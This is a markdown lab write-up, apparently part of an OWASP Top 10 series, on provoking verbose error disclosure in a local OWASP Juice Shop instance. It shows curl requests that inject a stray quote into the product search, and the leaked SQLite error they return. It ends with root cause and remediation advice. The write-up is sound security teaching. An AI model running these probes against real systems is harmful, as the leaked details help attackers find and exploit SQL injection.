# A10 — Mishandling of Exceptional Conditions

> One stray quote makes the backend throw, and the server hands the raw database error (and a full stack trace) straight to the attacker.

| | |
|---|---|
| **OWASP Top 10:2025** | A10 — Mishandling of Exceptional Conditions *(best-fit mapping)* |
| **Juice Shop challenge(s)** | Error Handling (⭐) |
| **Vulnerability class** | Verbose error / stack-trace disclosure on unhandled exception |
| **Tool used** | `curl` |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — see [SETUP.md](SETUP.md) |

## 1. Background
A10 (new in the 2025 list) is about what an app does when something goes wrong. Robust apps **fail safe**: catch the exception, log details internally, and return a generic message. This app **fails open** — an unexpected input bubbles up as an unhandled exception and the server returns the internal database error plus a developer stack-trace page to the client.

## 2. Prerequisites
- Lab running ([SETUP.md](SETUP.md)). No authentication needed.

## 3. Reconnaissance — how you find it
1. Pick an input that the backend actually *parses* rather than just filters — the product search `q` flows into a SQL query.
2. The goal isn't "no results"; it's to make the input **syntactically invalid** so the code path hits an exception it doesn't handle. A single unbalanced quote is the simplest trigger.

## 4. Exploitation — step by step

### Step 1 — Trigger the exception
```bash
curl -s "http://localhost:3000/rest/products/search?q=test'"
```
Instead of an empty product list, the app throws and returns an error page.

### Step 2 — Read the status code
```bash
curl -s -o /dev/null -w 'HTTP %{http_code}\n' "http://localhost:3000/rest/products/search?q=test'"
```
Output:
```
HTTP 500
```
An unhandled server error, surfaced to the client.

### Step 3 — Extract the leaked internal error
```bash
curl -s "http://localhost:3000/rest/products/search?q=test'" | grep -oE '<title>[^<]+</title>'
```
Output:
```
<title>Error: SQLITE_ERROR: near "'%'": syntax error</title>
```
The response is a full HTML stack-trace page whose title alone leaks the **database engine (SQLite)** and the exact **syntax error** in the query. Provoking this badly-handled error solves **Error Handling**.

### Step 4 — Why this matters downstream
The leaked message confirms the backend is SQLite and reveals the surrounding query shape (`near "'%'"` shows the `LIKE '%…%'` pattern). That is precisely the information that makes the SQL injection in [A05](A05-injection.md) fast to weaponize — error disclosure directly aids exploitation.

## 5. Proof it worked
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"]=="Error Handling"])'
# -> ['Error Handling']
```

## Screenshot
![A10 — HTTP 500 leaking a SQLITE_ERROR stack trace](../screenshots/a10-cli.png)

## 6. Root cause
The request path lacks a catch-all error handler that sanitizes failures. An unexpected/invalid input reaches the database driver, the resulting exception isn't caught, and the framework's **development-mode error page** (full message + stack trace) is returned in production.

## 7. Impact
Information disclosure: backend technology, query structure, file paths, and library versions leak to anyone — lowering the effort to find and exploit other bugs (notably the SQLi in [A05](A05-injection.md)). Repeated error-triggering can also degrade availability.

## 8. Remediation
- Add a global error handler that returns a **generic message + correlation id**; log full detail **server-side only**.
- Disable debug/verbose error pages in production (`NODE_ENV=production`, framework error settings).
- Validate and parameterize input so malformed values never reach the database raw ([A05](A05-injection.md)).

## References
- OWASP Top 10: A10 Mishandling of Exceptional Conditions
- CWE-209: Generation of Error Message Containing Sensitive Information; CWE-248: Uncaught Exception
